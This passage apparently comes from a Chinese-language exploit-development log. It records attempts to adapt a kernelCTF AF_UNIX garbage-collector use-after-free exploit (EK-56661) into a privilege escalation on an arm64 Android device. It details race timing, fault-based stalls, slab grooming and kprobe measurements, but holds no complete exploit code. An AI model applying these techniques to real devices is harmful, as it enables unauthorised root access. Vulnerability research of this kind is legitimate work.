count 变化，因此**很可能不存在欠计数**；但保守起见仍未 kill。
`pipe-user-pages-soft` 保持默认 16384；再积累 1–2 个 held 就会
再次触发 EPERM。下一步实验前建议重启或先处理这些 held 进程。

下一步优先级：先做 (1)+(2) 的组合实验：`num_dummy=300`、
recv timers 2000、spray 覆盖 8–10 ms，用 `scmcount` 直接判定
reclaim 是否发生；若仍无 count 变化，再考虑是否继续投入。

### 61.7 组合实验（2026-11-24，干净启动后）

- `num_dummy=300`、gc 1–60 µs（步进 1 µs）、800 次：
  **0 次命中**。300 个 socket 时 victim/receiver 检查之间的窗口
  太窄，1 µs 步进也未命中。
- `num_dummy=1000`、recv timerfd 2000（8 ms 风暴）、
  spray 400 批 ×2 / 20 µs（约 8 ms）：
  - `spray_offset=0`：800 次，0 命中；
  - `spray_offset=200 µs`：800 次，0 命中；
  - 所有尝试 `purged=0`，`scmcount` 仍全部是 receiver 的
    `(1,0)`，没有 victim count 变化。
- 解释：2000 个 hrtimer + 8 ms spray 的负载把 GC 的
  receiver 检查时序推出窗口，命中条件本身不再成立；单纯加长
  风暴/加大 spray 不是可行方向。
- `unix_collect_skb()` 顺序：对 SCC 顶点做
  `list_for_each_entry_reverse`，每个顶点取其 `edges` 链表首项
  的 predecessor，把该 predecessor 的接收队列 splice 到
  hitlist。拓扑上 victim 的队列（含 251-fd skb）可能较早被
  splice，但实测 purge 仍晚 2–8 ms；需要 `__unix_gc` 入口/返回
  探针确认这 2–8 ms 是 hitlist 顺序还是解锁后的调度延迟。

### 61.8 决策点

56661 的触发在 g142 可达，但 fpl 真正释放被 hitlist purge
推迟到 `scm_fp_dup` 之后 2–8 ms，官方 kernelCTF 时序无法直接
移植。继续投入需要下一层诊断（`__unix_gc` 入口/返回 + hitlist
顺序，或重排 cycle 让 victim skb 优先释放）；否则应把 LPE
目标转回已有 arm64 写原语的 98260/64560/99491 方向。

## 62. 56661：kworker_delay 突破与 dup 无法拉长（2026-11-24）

### 62.1 kworker_delay 是命中率的关键

固定 no-spray、1000 socket，逐个扫描 `kworker_delay`（各 400 次）：

| kworker_delay | 结果 |
|---|---|
| 10 µs | 0 命中 |
| 20 µs | 0 命中 |
| 30 µs | 0 命中（purged=1 且 none） |
| 50 µs | 0 命中（purged=1 且 none） |
| 80 µs | **第 12 次命中** |
| 120 µs | **第 6 次命中** |

官方固定 15 µs 在这台负载重的 Android 上经常赶不上：第一个
`__unix_gc` work 启动晚于 15 µs，recv 线程的第二次 `trigger_gc`
被 `queue_work` 去重，desync 根本不成立。80–120 µs 后命中率从
“800 次 0 命中”变为第 6–17 次即命中。

- num_dummy=300 + kworker=100 µs：第 216 次命中；
- num_dummy=600 + kworker=100 µs：第 17/90 次命中；
- num_dummy=30/100：400 次 0 命中（检查窗口太窄）。

### 62.2 解锁与 251-fd skb 释放的真实时间线

在 `__unix_gc+0x5a0`（`_raw_spin_unlock(&unix_gc_lock)` 之后第一条
指令，hitlist 遍历/释放循环的起点）挂 kprobe：

- 600 socket、kworker=100 µs、命中尝试：
  - victim dup 24 µs；
  - **unlock 在 dup 起点后约 0.1 µs**；
  - victim 的 251-fd skb 释放（`unix_destruct_scm count=251`）
    在 unlock 之后 **832 µs**。
- 1000 socket：unlock 后 **2.18 ms** 才释放，dup 73 µs。
- 释放延迟 ≈ 1.4 µs/socket，说明 victim 的接收队列在
  `unix_collect_skb()` 逆序遍历 SCC 时被 splice 得较晚，排在
  hitlist 靠后位置。

### 62.3 官方 timerfd 风暴在 g142 上无效

2000 个 timerfd（8 ms 风暴）、no-spray、600 socket、kworker=100 µs
命中后统计 victim dup 时长：

- min 4 µs，p50 15 µs，p90 40 µs，max **59 µs**。

timerfd 的 hrtimer 中断在该内核上几乎不能延长
`scm_fp_dup()` 的 get_file 循环；官方的 4 µs 风暴时序无法把
15 µs 的 dup 拉到 0.8–2 ms 的释放窗口。

### 62.4 victim send 顺序交换（拓扑 B）失败

交换两次 `send_fd(victim)` 的顺序（先 chain[last] 再 chain[0]）
试图改变 SCC/ hitlist 顺序：700 次尝试（含 gc 1–60 µs 扫描）
0 命中。victim/receiver 的检查顺序被破坏，该变体不可用，已回退。

### 62.5 结论与剩余路径

- 56661 的 desync + MSG_PEEK 触发已能稳定复现（kworker 80–120 µs）。
- 但 fpl 释放固定在解锁后 0.8–2 ms（随链长），而 dup 只能维持
  15–60 µs；官方 timerfd 风暴在 g142 上不能拉长 dup。
- 在 shell（无 CAP_SYS_NICE）威胁模型下，唯一可能无特权拉长
  get_file 循环的手段是 **对 251 个 pipe 文件的 refcount 制造
  竞争**（其他线程反复 dup/close 同一批 fd，让循环里的
  get_file 原子操作互相争用），把 15 µs 拉到 ~1 ms。该思路
  未验证，需实现 hammer 线程并用 `scmcount` 探针判定。
- 若该手段也无效，56661 在当前 g142 上不可实用，应把 LPE
  目标转回 98260/64560/99491。

### 62.6 设备状态

本轮 kworker/拓扑/风暴实验产生多个 no-spray held 子进程
（无 spray，理论上无欠计数，可安全清理或重启）。建议下一次
实验前重启，恢复干净状态和默认 pipe 限额。

## 63. 56661：refcount 竞争 hammer 与最终判定（2026-11-24）

### 63.1 hammer 实现

在 stage2 中加入 `--hammer-threads/--hammer-delay/--hammer-duration`：
在指定 CPU（默认 2/3/6/7）上反复对 251 个 pipe write-end fd 做
`dup()+close()`，让 `scm_fp_dup()` 的 `get_file()` 循环在同一个
`struct file` 的 refcount 缓存行上与 hammer 互相争用，试图把
15 µs 的循环拉长（shell 无 CAP_SYS_NICE，不能用 RT 抢占）。

### 63.2 实测

- 600 socket、4 hammer、命中第 71 次（gc=1000/dup=1700）：
  victim dup 时长 min 141 µs、p50 244 µs、p90 549 µs、
  max 1363 µs（无 hammer 时 15–60 µs）；
- 300 socket、2 hammer、命中第 62 次（gc=3000/dup=2900）：
  min 112 µs、p50 299 µs、p90 886 µs、max 2734 µs；
- 但两次实验都是：
  - **0 个** victim dup 区间包含 251-fd 释放；
  - **0 个** `count<251` 的 victim 循环事件（`scmcount` 仍全是
    receiver 的 `(1,0)`）；
  - hit 尝试的最近 251-fd 释放在 dup 之后 **0.9–6.8 ms**。

### 63.3 为什么 hammer 也失败

hammer/spray 的 CPU 负载在拉长 get_file 循环的同时，也把 GC
kworker 的 hitlist purge 推迟了更多（无负载时 300/600 链的释放
延迟约 0.4/0.8 ms，有负载时 0.9–6.8 ms）。dup 的 p90 只有
0.5–0.9 ms，仍短于负载下的释放延迟；net window 始终不重叠。
官方的 timerfd 风暴本应在不占 CPU 的情况下完成这个 stall，但
它在 g142 上无效（§62.3）。

### 63.4 最终判定

在 g142（6.12.58，Android 17）上，以无特权 shell 为威胁模型：

- **触发层可达且已稳定复现**：kworker_delay 80–120 µs + 长 cycle，
  命中率可达 1/6–1/90；`scm_fp_dup` 的 count 重读机制已用 kprobe
  精确验证。
- **欠计数层不可达**：fpl 真正释放在 hitlist purge 中，距 unlock
  0.4–2 ms（随链长 ~1.4 µs/socket）；官方 timerfd 风暴不能拉长
  dup；refcount hammer 能拉长 dup 但同样/更多地推迟 purge。
- 因此 56661 在 g142 上**不可实用**。工程保留
  `<workspace>/ek56661/`
  的 Rust 触发/诊断代码与 kprobe 方法（`scmcount`、`unixdest251`、
  `__unix_gc+0x5a0`、kworker_delay 扫描），作为后续 AF_UNIX
  研究的资产。

### 63.5 下一步

转向已有 arm64 写原语/适配基础的 98260、64560、99491 方向，
优先完成单一 CVE 的独立 LPE；56661 不再继续投入定时/回收
实验。

## 64. 56661 公开资料复查（2026-11-24）

### 64.1 官方材料

- kernelCTF 提交 `exp533`，作者 `sysroot314`（即漏洞报告者
  Igor Ushakov），2026-08-28 随 PR #416 合入
  `google/security-research`；目标 `lts-6.12.93`，
  metadata 标注 **~99% across 100 runs**，不需要单独的
  KASLR 泄漏。
- `docs/exploit.md` 描述的正是我们移植的
  `scm_fp_list → file → pipe_buffer` 链。
- 修复 `d82ba05263c6`；同一交互的历史修复还有
  CVE-2026-23394（`e5b31d988a41`）与 CVE-2021-0920
  （`cbcf01128d0a`）。稳定版修复点为 6.12.95。

### 64.2 公开 PoC：sgkdev/bad_garbage

2026-08 发布，仓库无标准许可证，约 28 stars。README 明确：

- 单向量（MSG_PEEK only）；
- 覆盖 6.12 ≤ 6.12.94（RHEL 10.2 / Alma 10 / Debian 13 /
  Ubuntu 6.17 等），我们的 6.12.58 在范围内；
- 技术栈：`lib_fault` 的 mmap/iovec EFAULT 同步、
  `simple_xattr`（value ~4000 B）伪造 `scm_fp_list` /
  `user_struct` / `pipe_buffer`、Dirty Pagetable（x86_64）
  收尾；
- README 注明按 <8 CPU 设计（本机 8 核，需要调整）。

### 64.3 关键差异：数据拷贝在 scm_fp_dup 之前

6.12 `unix_stream_read_generic()` 的 MSG_PEEK 路径顺序是：

```
chunk = recv_actor(...)        /* skb_copy_datagram_msg，拷贝用户 iovec */
...
if (UNIXCB(skb).fp)
    unix_peek_fds(&scm, skb);  /* 这里才 scm_fp_dup */
```

公开 PoC 用 lib_fault 把目的 iovec 的冷页（file-backed
MAP_PRIVATE + madvise(DONTNEED)）排成缺页/EFAULT 屏障，
让 victim 线程在**数据拷贝阶段**停住；主线程此时触发 GC，
fpl 被 hitlist purge 释放并可由 spray 回收；victim 恢复后
才进入 `unix_peek_fds → scm_fp_dup`，读到的是伪造/回收后的
fpl。

这与我们此前尝试完全不同：它**不需要拉长 scm_fp_dup 的
get_file 循环**，而是把释放/回收放在 dup 之前的可停窗口里，
从而绕开 §61–63 的 hitlist purge 时序墙。

### 64.4 g142 适配性

- `lib_fault`：普通 `mmap`/`madvise`/`mprotect` + 文件冷页，
  不使用 userfaultfd，无特权即可，arm64 可移植。
- `simple_xattr`：源码注释明确它**只存在于 tmpfs/shmem**；
  g142 `CONFIG_TMPFS_XATTR=n`，Android 上也没有可写的
  /tmp、/dev/shm tmpfs，`xattr.c` 会 fail-first。伪造 fpl 的
  核心 spray 在本机不可用；需要替代的“任意内容 kmalloc-4k
  slab 对象”（候选：带 ~3.7 KB payload 的 skb head，同为
  kmalloc-4k；headroom 偏移/生命周期需要验证）。
- 收尾：Dirty Pagetable / pagemap 是 x86_64 leaf PTE 方案，
  arm64 需要换成 cred/SELinux 或 arm64 页表原语。
- CPU 数：PoC 按 2–7 核调参，g142 8 核需要重新校准
  victim/main 的 pin 与延迟。

### 64.5 复评

56661 的判定从 §63.4 的“不可实用”修正为：**存在另一条可能
可行的路线**。fault-sync + fake fpl 能绕开 hitlist purge 时序，
但前提是先在 g142 上找到替代 simple_xattr 的任意内容
kmalloc-4k slab spray，并把最终原语换成 arm64。该路线工作量
大于继续调官方 exploit，但比“拉长 dup”有明确的机制依据。

下一步选项：

1. 研究替代 spray（skb head 4k）并做最小 fault-sync 原型；
2. 仍按 §63.5 转 98260/64560。

相关资料：

- kernelCTF 提交与源码：
  https://github.com/google/security-research/tree/main/pocs/linux/kernelctf/EK-56661_lts
- 公开 PoC：https://github.com/sgkdev/bad_garbage
- 修复公告：
  https://lore.kernel.org/linux-cve-announce/2026070436-EK-56661-f969@gregkh/
- NVD：https://nvd.nist.gov/vuln/detail/EK-56661

## 65. 56661 fault-sync 原型进展（2026-11-24）

### 65.1 冷页停顿验证（无特权）

Rust 工程新增 `faultprobe`：把 128 个 1 字节 iovec 按 4 KiB 间距
散射到一个 file-backed MAP_PRIVATE 冷映射
（`madvise(MADV_DONTNEED)` 后），`recvmsg(MSG_PEEK)` 携带 1 个
SCM fd。实测（App 域）：

- 冷页 scatter：`recvmsg` 128 字节耗时 **241 µs**；
- 热匿名页对照：**3 µs**。

机制成立：数据拷贝在 `unix_peek_fds()`/`scm_fp_dup()` 之前，
冷页缺页可以把 victim 停在 dup 之前，且只用普通
mmap/madvise，无需 userfaultfd。

### 65.2 接入 race 后的结果

- victim 消息改为 1024 字节 + 251 个 fd；接收端用 1024 个
  冷页 scatter（约 2 ms 拷贝）。
- 400 次 fault 扫描（num_dummy=600、kworker=100 µs、
  gc 0.5–20 µs、dup 1–3 µs、CPU4/5 的 1-fd fpl spray）：
  - `purged=4`，全部 `peek none`（队列/peek 失败）；
  - 396 次 `peek251, purged=0`；
  - **没有一次 `peek_count=1`**（若 fpl 在 dup 前被 1-fd fpl
    回收，peek 会只拿到 1 个 fd）；
  - `scmcount` 仍全部是 receiver 的 `(1,0)`，victim fpl 无
    count 变化。
- 解释：冷页停顿有效，但“官方 chain + 固定 gc_delay/close”
  的竞争拓扑不能把 GC 的 unlink/free 放在
  “recv 已取到 skb、但 peek 尚未读 cb.fp”的窗口里；4 次
  purge 都发生在 recv 取到 skb 之前。

### 65.3 结论与下一步

公开 PoC 的竞争结构是 **ring + `double_schedule`（两次 close
夹一个 spin）+ `peekn` 恢复 + canary oracle**，不是官方的
chain/固定延迟。要把 fault-sync 路线做出来，需要按
`race.c` 的 ring/oracle 拓扑用 Rust 重新实现（干净室，不复制
代码），再把 victim 的 MSG_PEEK 数据拷贝接到冷页 scatter，
用 1-fd fpl 或 skb-head 4k spray 验证 pre-dup reclaim
（`peek_count=1` / victim `scmcount count=1`）。

如果 ring/oracle 拓扑在 g142 上仍不能得到该窗口，56661
就只剩“替代 4k 可控 spray + arm64 收尾”这两道更远的门槛。

## 66. 56661 ring/oracle 竞争在 g142 复现（2026-11-24）

### 66.1 Rust ring 框架

在 `src/ring.rs` 中按公开 PoC 的机制干净室重写（未复制代码）：

- `bind_node`：抽象地址的自绑定 DGRAM 节点；
- `build_ring(n,k)`：A socketpair + n 个 ring 节点 + B 句柄 +
  canary c0，按 step 0…n+4 发送 fd，关闭除 a_send/B 外的
  用户态引用；
- `double_schedule(close_delay)`：两次 close 夹一个 `spin`（真实
  spin 计数，非 ns），制造 `gc_in_progress` desync；
- `peekn(B)` 取回 head fds，`close(B)`，`canary_empty(c0)` 判定
  SCC 是否被 GC 清空；`oracle_barrier` 二次触发 GC 后再判定。

### 66.2 实测 win 率

- n=300、k=30 网格：`close=200, res=1` 约 **13 wins/s**
  （29115 tries），其他组合稀疏。
- n=1500、k=100、默认 `close=1000, res=10000`：1 s 窗口内
  多次复跑得到 **1–109 wins**，单窗口 per-try 最高约 **25%**
  （短窗口、tries 400–12000 抖动大）。
- 显式网格 close 50–500 / res 0–1000：最佳
  `close=150, res=1000` 24/15741（0.15%），
  `close=50/300/500, res=1000` 各有几次；
- 结论：**ring/oracle 的 SCC-death 竞争在 g142 上真实可用**，
  最佳区间在 close≈1000、res≈10000 附近（与 PoC 的
  [200,2000]×[1,1e6] 搜索空间一致，具体值需按本机 spin 校准）。

### 66.3 下一步

1. 把 victim 线程接入 ring 竞争：fire V（冷页 scatter 的
   `recvmsg(MSG_PEEK)`）→ 主线程 `double_schedule`/`peekn`/
   `close(B)`/oracle；让 V 的 2 ms 级拷贝跨过 SCC 的释放，
   V 恢复后 `scm_fp_dup` 读的是被释放/回收的 skb/fpl。
2. 用 `peek_count=1` / victim `scmcount count=1` 验证 pre-dup
   reclaim；再接入 1-fd fpl 或 skb-head 4k spray。
3. 之后才是替代 simple_xattr 的伪造 fpl spray 与 arm64 收尾
   （cred/SELinux），以及最终干净设备验证。

## 67. 56661 ringrace：victim 集成与 reclaim 时序（2026-11-24）

### 67.1 实现

`ringrace` 按公开 PoC 的 race_run 顺序：

```
double_schedule(close) -> spin(resurrect) -> peekn(B)
-> close(B) -> fire V(a_dup) -> oracle(canary) -> 等 V done
```

- V 线程 pin CPU1，fire 后用 1024 冷页 scatter 对 a_dup 做
  `recvmsg(MSG_PEEK)`，SCM 为 ring 的 victim skb（2048 字节
  payload + fd B）；
- 主线程在 fire 后启动 marker spray（2048 字节 0x47 的
  DGRAM skb head，CPU 0/2–7），并等 V 的拷贝写出第一页
  （payload 0x42）后再跑 oracle；
- win 时扫描 fault map 的 1024 个页首字节：
  - 0x42 = 原始 victim 数据（未被回收）；
  - 0x47 = marker spray 回收（UAF 读成功）；
  - 0x41 = 未拷贝（EFAULT/失败）。

### 67.2 结果（n=1500/k=100, close=1000, res=10000, 5 s）

- 19 次 win（stage 1 与 stage 3 都有），V 的 SCM count：
  - `vcount=1`：拷贝完成并安装了 victim fpl 的 fd B；
  - `vcount=-1`：拷贝失败（EFAULT/队列已失）。
- 扫描：`changed=1024, marks=0`（vcount=-1 时是未拷贝的
  0x41；vcount=1 时是原始 0x42），**没有任何 0x47**。
- 即 marker spray 在 V 的拷贝期间从未接管 S 的 skb head。

### 67.3 解读

1. S 的 skb head 释放在 GC hitlist purge 中；其时机与 V 的
   1024 页拷贝窗口（约 2 ms）不一定重叠，尤其 stage 1 win
   （oracle 前 SCC 已死）时释放可能早于 fire。
2. 更关键的是缺少公开 PoC 的 **SLUB co-location groom**
   （lib_slubfw：`slub_prepare/allocate` + scc_build_cb 在
   ring 构建时把 cg-4k xattr 与 victim skb 交错放置）。
   本机无 tmpfs xattr，且我们尚未实现对应的 groom，简单
   跨 CPU skb-head spray 命中 freed slot 的概率很低。
3. `vcount=1` 说明 victim fpl 的 fd B 仍可读；要看到
   pre-dup fpl reclaim，需要 xattr/fake fpl 或替代 4k 对象
   真正落在 freed slot 上。

### 67.4 下一步

1. 实现 libfault 风格的 EFAULT 边界/部分重映射，让 V 的拷贝
   在受控前缀停住，主线程按进度触发 GC，使 S 的释放落在
   拷贝窗口内。
2. 实现 SLUB groom（或用 pipe_buffer/skb-head 在同 CPU
   预占/交错），提高 marker/fake 对象命中 freed skb head 的
   概率；这是本机无 xattr 时最关键的一步。
3. 之后再回归 fake fpl（scm_fp_list/user_struct/pipe_buffer
   伪造）与 arm64 收尾。

### 67.5 major-fault 与 spray drain 后的复测（2026-11-24）

- 在每次尝试前对 fault map 文件做
  `posix_fadvise(POSIX_FADV_DONTNEED)`，丢弃 page cache；
  V 的 1024 页 scatter 拷贝因此产生 major fault，实测
  `vdur_us` 达 **3189–7054 µs**（此前 minor fault 约 2 ms）。
- 发现 spray 只发不读：DGRAM 发送缓冲（1 MB，约 500 条）
  很快填满，之后 `send` 全部 EAGAIN，free 后的 skb head
  没有新的分配去接管。加入持续 `recv` 的 drain 线程后，
  spray 在整个 V 拷贝窗口内持续 alloc/free churn。
- 复测（n=1500/k=100，close=1000/res=10000）：
  - `vcount=1` 的 win 中 V 拷贝耗时 3–7 ms，map 的 1024 个
    页首字节**全部是 0x42**（原始 victim payload），
    `marks=0`；
  - `vcount=-1` 的 win 仍是 V 开始前队列已被清空
    （vdur 仅 6–9 µs）。
- 结论：释放时机已不是主要矛盾（拷贝窗口已覆盖 ms 级），
  **reclaim 失败于缺少 SLUB co-location groom**：
  公开 PoC 用 lib_slubfw 的 `slub_prepare/allocate` +
  `scc_build_cb` 在 ring 构建时把 cg-4k xattr 与 victim skb
  交错放置，并在释放后原地 respray；我们目前只是跨 CPU
  盲目发送 2048 字节 skb，几乎没有命中 victim skb head 的
  slab。

### 67.6 下一步 groom 方案

1. 在 ring 构建的 victim send 前后，于**同一 CPU** 上分配
   若干 2048 字节 marker skb，填充 victim skb head 所在的
   kmalloc-4k slab（8 obj/slab）；
2. S 释放后，在释放 CPU/同一 partial slab 上 free 一批
   marker 并立即重发，利用 SLUB freelist/partial 接管
   S 的 slot；
3. 若 skb-head groom 可行，再把 marker 内容换成 fake fpl
   （scm_fp_list/user_struct/pipe_buffer 字段），进入
   pre-dup fake fpl 路径；
4. 仍无 tmpfs xattr，故 fake fpl 必须用 skb-head 的
   2048 字节可控 payload 承载。

### 67.7 第一版 co-location groom 结果（2026-11-24）

- 在 ring 构建的 victim send 前/后，于主线程（pin CPU0）发送
  7 + 8 个 2048 字节 marker skb，试图填满 victim skb head 所在
  的 kmalloc-4k slab（8 obj/slab）；
- V 拷贝窗口内，另一个 pin CPU0 的 churn 线程对 marker 做
  `recv`（free）+ `send`（alloc）；
- 实测（n=1500/k=100，5 s）：仅 2 次 win，**marks=0**；
  churn 与主线程抢 CPU0，win 率也明显下降。
- 失败原因判断：
  - victim skb head 在 GC kworker 的 CPU 上释放，其 slab
    进入的是该 CPU 的 partial/freelist；CPU0 的 churn 未必
    能看到；
  - SLUB `CONFIG_SLAB_FREELIST_RANDOM=y`，7+8 个 marker
    不保证与 S 同 slab，且 freelist 顺序随机；
  - 需要 lib_slubfw 那种按释放 CPU 动态 pin、 freelist
    整形的 groom，而不是固定 CPU0 的简单 churn。
- 下一步：为 build/churn/主线程/race 分配互不冲突的 CPU
  （如 build+churn=0、V=1、spray=2–5、drain=6、main=7），
  并按 GC kworker 的实际 CPU（可用 kprobe 记录）调整 churn
  的 pin；或改用同 CPU 的 pipe_buffer/skb-head 预占模式。

### 67.8 阶段性评估

- ring/oracle 竞争、受害者 fault 拷贝、major-fault 拉长
  窗口都已验证；当前唯一未打通的环节是 **SLUB co-location
  reclaim**。
- 该环节在无 tmpfs xattr 的 g142 上需要自行实现
  lib_slubfw 等价物；之后还有 fake fpl 内容构造与 arm64
  收尾。工作量仍大，但路径是明确的。

### 67.9 CPU 分离后的复测（2026-11-24）

按 §67.7 调整角色：

- build + marker 预填：CPU0；
- groom churn：CPU0/4/5（kprobe 里 251-fd 释放最集中的
  CPU 是 4/5）；
- victim V：CPU1；marker spray：CPU2/3；drainer：CPU6；
  主 race 线程：CPU7。

5 秒实测：8 wins / 970 tries；V 拷贝 3.5–7.2 ms；
map 仍全部是原始 0x42，**marks=0**。

结论：简单的多 CPU marker churn 仍无法接管 victim skb
head 的 slab。需要的不是“多发包”，而是 SLUB 整形：
per-slab/CPU partial 控制、freelist 顺序整形，或一个
xattr 等价物的 build-time interleave + 原地 respray。
这已是独立于 race 引擎的另一个子系统（lib_slubfw 级别）。

### 67.10 本阶段收束

- 已可用：ring/oracle SCC-death 竞争（最高约 109 wins/s）、
  victim fault 拷贝（major fault 3.5–7.2 ms）、major-fault
  时序与 spray drain。
- 未打通：SLUB co-location reclaim；之后的 fake fpl 内容
  与 arm64 收尾尚未开始。
- 下一阶段主线：实现 lib_slubfw 等价的 skb-head groom
  （构建期 interleave + 释放 CPU 的原地 respray），打通
  marker/fake fpl 回收后，再做 scm_fp_list/user_struct/
  pipe_buffer 伪造与 arm64 cred/SELinux 收尾。

### 67.11 400-marker / 4-free-8-alloc 复测（2026-11-24）

按 lib_slubfw 的“排空 + 交错 + 超额分配”思路加强 groom：

- ring 构建前先发 **400 个** 2048 字节 marker skb，试图排空并
  填充 kmalloc-4k 的现有 slab，再让 victim S 落在 marker
  同一个 slab；
- S 后补 8 个 marker；
- churn 改成 PoC 的 **4-free / 8-alloc** 批次（多出的分配应
  消耗 slab freelist 中的 S slot），而不是 1:1 交替；
- 实测（6 s）：7 wins / 1150 tries；`vcount=1` 的 V 拷贝
  4.6–7.6 ms；map 仍全部 0x42，**marks=0**。

结论：即使做了排空与超额分配，也没看到 S slot 被 marker
接管。说明我们对实际释放的 slab/CPU 以及 SLUB freelist
行为的估计仍有偏差，需要仪表化，而不是继续盲调。

### 67.12 下一阶段：先观测，再整形

1. **定位真实释放点**：对 victim skb 的 `skb_release_data`/
   `kfree(head)` 或 `kmem_cache_free` 挂 kprobe，拿到 head
   地址与释放 CPU/时间；确认它与 V 拷贝窗口、marker slab
   的关系。
2. **slabinfo 观测**：root 定时读
   `/proc/slabinfo` 的 `kmalloc-4k` active/total，观察
   400 marker → S → churn 的 slab 迁移；必要时用
   `slabinfo` 的 per-CPU（debugfs）信息。
3. **复刻 lib_slubfw**：细读 `lib_slubfw.c` 的
   `slub_prepare/allocate`、`scc_build_cb` 与 CPU 选择逻辑，
   在 Rust 中实现等价整形；重点是其如何选择/固定释放 CPU
   与 freelist 顺序。
4. 只有仪表化确认 S slot 的 address/CPU 后，再设计
   marker/fake fpl 的 interleave/respray。

在此之前，56661 的 race/fault 引擎保留为已验证资产；
LPE 主线仍未完成。

## 68. 56661：victim skb 释放点仪表化（2026-11-24）

### 68.1 kprobe

对 SCM skb 析构点：

```
p:skbfree unix_destruct_scm \
    fpl=+0x38(%x0):u64 \
    first=+0(+0xe0(%x0)):u8
filter: first == 66            # victim payload 0x42
```

- `+0x38` 是 `UNIXCB(skb).fp`（`sk_buff.cb`@40 + `unix_skb_parms.fp`@16）；
- `+0xe0` 是 `skb->data`；只匹配 payload 首字节 0x42 的 victim
  skb（marker 是 0x47，ring 其他 skb 是 'x'）；
- 与 `scm_fp_dup` 的 `fpl=%x0` 做地址匹配，只取 V 线程
  （pin CPU1）的 dup，避免主线程 CPU7 上的 fpl 地址复用碰撞。

### 68.2 n=300 实测（14 wins）

- victim skb 释放 CPU：0/1/4/5；
- V（CPU1）的 `scm_fp_dup` 到释放的间隔：
  - 多数 **1.2–2.3 ms**；
  - 个别 4 µs（释放紧跟 dup）。
- 即：oracle win 发生时队列已被摘空，但 hitlist 里
  victim skb 的真正释放仍比 V 的 dup 晚 1–2 ms。
- 我们的 1024 页 major-fault 拷贝约 **5 ms**，dup 在拷贝
  末尾；释放还要再晚 1–2 ms，正好落在窗口之外。

### 68.3 结论与选项

- 要把释放纳入 dup 之前的窗口，需要以下之一：
  1. 把拷贝再拉长 1–2 ms（更慢的缺页源、libfault 的
     EFAULT 分段/重映射、或更多页——但 iovec 上限 1024）；
  2. 把 S 在 hitlist 中的位置前移（改变 A/S 的收集顺序、
     缩小 n、或调整 ring 拓扑）；
  3. 让 GC 的 walk+purge 更早/更快（close(B) 相对
     fire 提前、或减少 hitlist 工作量）。
- 释放 CPU 为 0/1/4/5；后续 groom/churn 必须覆盖这些 CPU，
  尤其 CPU1（V 所在，不能简单用用户线程 churn）与 CPU4/5。
- 目前所有 win 的 map 仍是 0x42、`marks=0`；SLUB reclaim
  尚未发生，因为释放根本不在 dup 之前。

### 68.4 下一步

1. 优先做“缩短/前移 hitlist 释放”：尝试更小的 n、或调整
   ring 构建顺序让 A/S 更早被 `unix_collect_skb` 收集；
   用 skbfree kprobe 量化新的 dup→free 间隔；
2. 若仍差 1–2 ms，再实现 libfault 的 EFAULT 分段重映射，
   把 V 的拷贝精确停/续到释放时刻；
3. 释放进入 dup 之前后，再回到 SLUB reclaim/groom 与
   fake fpl。

## 69. 56661：MADV_RANDOM 与 fire-delay 扫描（2026-11-24）

### 69.1 MADV_RANDOM

- 给 fault map 加 `madvise(MADV_RANDOM)`（公开 lib_fault 也这样做，
  关闭 readahead，让每页独立 major fault），每次尝试前
  `madvise(DONTNEED)` + `posix_fadvise(DONTNEED)`。
- n=300、6 s：18 wins；V 拷贝 5.6–7.3 ms（与之前相近，
  存储页读取没有显著变慢）；map 仍 0x42，`marks=0`。
- skbfree kprobe 复测：victim 释放仍在 V 的 dup 之后。

### 69.2 fire-delay

新增 `--fire-delay`（close(B) 后、fire V 前的 spin 计数），
试图让 V 的 ~6 ms 拷贝末尾正好撞上 close(B) 后约 7–8 ms
的释放：

| fire-delay | wins | 现象 |
|---|---|---|
| 0 | 3 | 有 vcount=1，marks=0 |
| 200k | 2 | 出现 vcount=-1 |
| 500k | 1 | vcount=-1 |
| 1M | 0 | — |
| 2M | 0 | — |

延迟稍大，V 启动时队列已被 unix_collect_skb 摘空（vcount=-1）。
说明 close(B)→unlink 的窗口是亚毫秒级，不能靠推迟 fire 来
对齐；close/res 与 GC 的时序需要从另一侧调整。

### 69.3 当前精确差距

- V 的拷贝约 6 ms，dup 在拷贝末尾；
- victim skb 的 hitlist 释放在 dup 之后 1–2 ms；
- 需要把拷贝再拉长 1–2 ms，或让释放提前 1–2 ms；
- 1024 iovec 上限与 ~6 µs/fault 的存储读取使拷贝难以继续
  拉长；fire 不能推迟（unlink 窗口太窄）。

### 69.4 下一步

1. 用 skbfree 仪表化扫描 **close/res 组合**，寻找
   “释放早于 V dup” 的时序（而不是只优化 win 率）；
2. 复刻公开 PoC 的 libfault EFAULT 分段/重映射，让 V 的
   拷贝按主线程控制的节奏停/续，跨越释放时刻；
3. 或调整 ring/A 的 hitlist 收集顺序，让 S 更早释放；
4. 释放进入 dup 之前后，再继续 SLUB reclaim/groom 与
   fake fpl。

### 69.5 close/res 组合扫描（2026-11-24）

在 n=300、4 s 窗口下，用 skbfree kprobe 逐个测量 ringcal 中
有 win 的组合（每次 1 次 win/free）：

| close | res | free CPU | free - V dup |
|---|---|---|---|
| 200 | 1 | 0 | 1729 µs |
| 200 | 100000 | 1 | 1780 µs |
| 500 | 100000 | 5 | 2134 µs |
| 1000 | 1000000 | 2 | 2193 µs |
| 150 | 1000 | 4 | 1811 µs |
| 1000 | 10000 | 5 | 2823 µs |

- 所有组合都是 **free 在 V 的 `scm_fp_dup` 之后 1.7–2.8 ms**，
  没有出现“V dup 在 free 之后”的 UAF 窗口；
- 释放 CPU 分布 0–6，说明 kworker 落点随机；
- close/res 只改变 GC 调度/win 率，不改变 victim skb 在
  hitlist 中的次序，因此无法把释放提前到 dup 之前。

结论：在当前单次 `recvmsg` 的 fault 拷贝模型下，释放总是
晚于 dup 1.7–2.8 ms；要跨过这段差距，必须：
1. 复刻 libfault 的 EFAULT 分段/重映射（让 V 的拷贝在
   释放前后被主线程分段放行），或
2. 改变 `unix_collect_skb` 中 A/S 的收集次序使 S 更早
   释放（拓扑级修改）。

这两项都不是继续扫参数能解决的，需要新的实现。

## 70. 56661：no-load 长窗口与 0 µs 边界（2026-11-24）

### 70.1 负载假设

怀疑我们 8+ 线程的 spray/churn 拖慢 GC walk/purge，使 free 晚于
dup。给 ringrace 加 `--no-load` 关闭 spray/groom 激活后复测：

- no-load 4 s：free 仍在 dup 之后（4 µs、1.4 ms、2.9 ms）；
- 说明负载不是根因，但**负载确实会把 free 推迟**（with-load
  的 free−dup 为 1.7–2.8 ms）。

### 70.2 25 秒长 trace（no-load，n=300）

- 11 wins / 3057 tries；skbfree 12 次；
- 解析 V（CPU1）dup 与 fpl 匹配的 free：
  - **free-before-dup = 0**；
  - free-after-dup = 12；
